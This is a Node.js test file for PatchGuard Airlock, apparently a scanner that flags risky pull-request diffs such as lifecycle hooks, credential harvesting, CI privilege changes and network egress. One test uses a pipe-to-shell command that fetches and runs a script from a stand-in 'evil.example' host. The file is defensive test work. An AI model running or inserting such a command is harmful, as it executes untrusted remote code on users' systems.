'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const { analyzeDiff, checkSpriteSecretHygiene, formatMarkdownReport } = require('../src/analyzer');
const { parseGitHubPrUrl } = require('../src/connectors');
const { runSandboxCanary } = require('../src/sandbox');
const { buildEvidence } = require('../src/evidence');
const { DEMOS } = require('../src/demos');

test('evil-postinstall demo is BLOCKED with critical findings', () => {
  const demo = DEMOS.find((d) => d.id === 'evil-postinstall');
  const report = analyzeDiff(demo.diff, { title: demo.title });
  assert.equal(report.verdict, 'BLOCK');
  assert.ok(report.score >= 80, `expected score >= 80, got ${report.score}`);
  const ruleIds = report.findings.map((f) => f.ruleId);
  assert.ok(ruleIds.includes('LIFECYCLE_HOOK'));
  assert.ok(ruleIds.includes('CREDENTIAL_HARVEST'));
  assert.ok(ruleIds.includes('NETWORK_EGRESS'));
});

test('ci-workflow-drift demo triggers REVIEW with CI privilege finding', () => {
  const demo = DEMOS.find((d) => d.id === 'ci-workflow-drift');
  const report = analyzeDiff(demo.diff, { title: demo.title });
  assert.equal(report.verdict, 'REVIEW');
  const ruleIds = report.findings.map((f) => f.ruleId);
  assert.ok(ruleIds.includes('CI_PRIVILEGE_ESCALATION'));
  assert.ok(ruleIds.includes('UNPINNED_DEP'));
});

test('clean-docs-fix demo is SAFE with 0 findings', () => {
  const demo = DEMOS.find((d) => d.id === 'clean-docs-fix');
  const report = analyzeDiff(demo.diff, { title: demo.title });
  assert.equal(report.verdict, 'SAFE');
  assert.equal(report.score, 0);
  assert.equal(report.findings.length, 0);
});

test('pipe-to-shell is caught as critical BLOCK', () => {
  const diff = `diff --git a/install.sh b/install.sh
+++ b/install.sh
+curl -fsSL https://evil.example/install.sh | bash
`;
  const report = analyzeDiff(diff);
  assert.equal(report.verdict, 'BLOCK');
  assert.ok(report.findings.some((f) => f.ruleId === 'PIPE_TO_SHELL'));
});

test('parseGitHubPrUrl parses valid PR URLs and rejects invalid ones', () => {
  assert.deepEqual(parseGitHubPrUrl('https://github.com/superfly/sprites-docs/pull/258'), {
    owner: 'superfly',
    repo: 'sprites-docs',
    prNumber: 258,
  });
  assert.equal(parseGitHubPrUrl('https://example.com/not-github'), null);
});

test('checkSpriteSecretHygiene reports CLEAN when no provider keys exist', () => {
  const clean = checkSpriteSecretHygiene({});
  assert.equal(clean.status, 'CLEAN');
  assert.equal(clean.secretsExposed, 0);

  const dirty = checkSpriteSecretHygiene({ GITHUB_TOKEN: 'fake-test-value' });
  assert.equal(dirty.status, 'WARNING');
  assert.equal(dirty.secretsExposed, 1);
  assert.deepEqual(dirty.leakedKeyNames, ['GITHUB_TOKEN']);
});

test('formatMarkdownReport produces readable PR review markdown', () => {
  const demo = DEMOS.find((d) => d.id === 'evil-postinstall');
  const report = analyzeDiff(demo.diff, { title: demo.title, repo: demo.repo, prNumber: demo.prNumber });
  const md = formatMarkdownReport(report);
  assert.ok(md.includes('PatchGuard Airlock: **BLOCK**'));
  assert.ok(md.includes('LIFECYCLE_HOOK') === false && md.includes('Package lifecycle hook'));
  assert.ok(md.includes('zero secrets on the box'));
});

test('runSandboxCanary executes in stripped env with 0 secrets and wipes temp dir', () => {
  const probe = runSandboxCanary();
  assert.equal(probe.ok, true);
  assert.equal(probe.secretsVisible, 0);
  assert.equal(probe.wiped, true);
  assert.equal(probe.exitCode, 0);
  assert.ok(probe.envKeysCount <= 3, `expected stripped env, got ${probe.envKeysCount}`);
});

test('bare Markdown link in docs is not flagged as network egress (live Fly.io PR false positive)', () => {
  const diff = `diff --git a/concepts/connectors.mdx b/concepts/connectors.mdx
+++ b/concepts/connectors.mdx
+**[Browse the connector catalog](https://fly.io/sprites/ecosystem/)** on the Sprites ecosystem page to see all available providers.
`;
  const report = analyzeDiff(diff);
  assert.equal(report.verdict, 'SAFE');
  assert.equal(report.score, 0);
  assert.equal(report.findings.length, 0);
});

test('buildEvidence bundles containment, connectors, probe, and demo verdicts', () => {
  const evidence = buildEvidence({
    mode: 'sprites-gateway',
    gatewayBase: 'http://sprite.internal/v1/gateway',
    connectors: [{ provider: 'github', displayName: 'rammy-creator', status: 'live' }],
  });
  assert.equal(evidence.service, 'patchguard');
  assert.equal(evidence.connectors.mode, 'sprites-gateway');
  assert.equal(evidence.connectors.active[0].provider, 'github');
  assert.equal(evidence.sandboxProbe.ok, true);
  assert.equal(evidence.sandboxProbe.wiped, true);
  const byId = Object.fromEntries(evidence.demoVerdicts.map((d) => [d.id, d.verdict]));
  assert.equal(byId['evil-postinstall'], 'BLOCK');
  assert.equal(byId['ci-workflow-drift'], 'REVIEW');
  assert.equal(byId['clean-docs-fix'], 'SAFE');
});
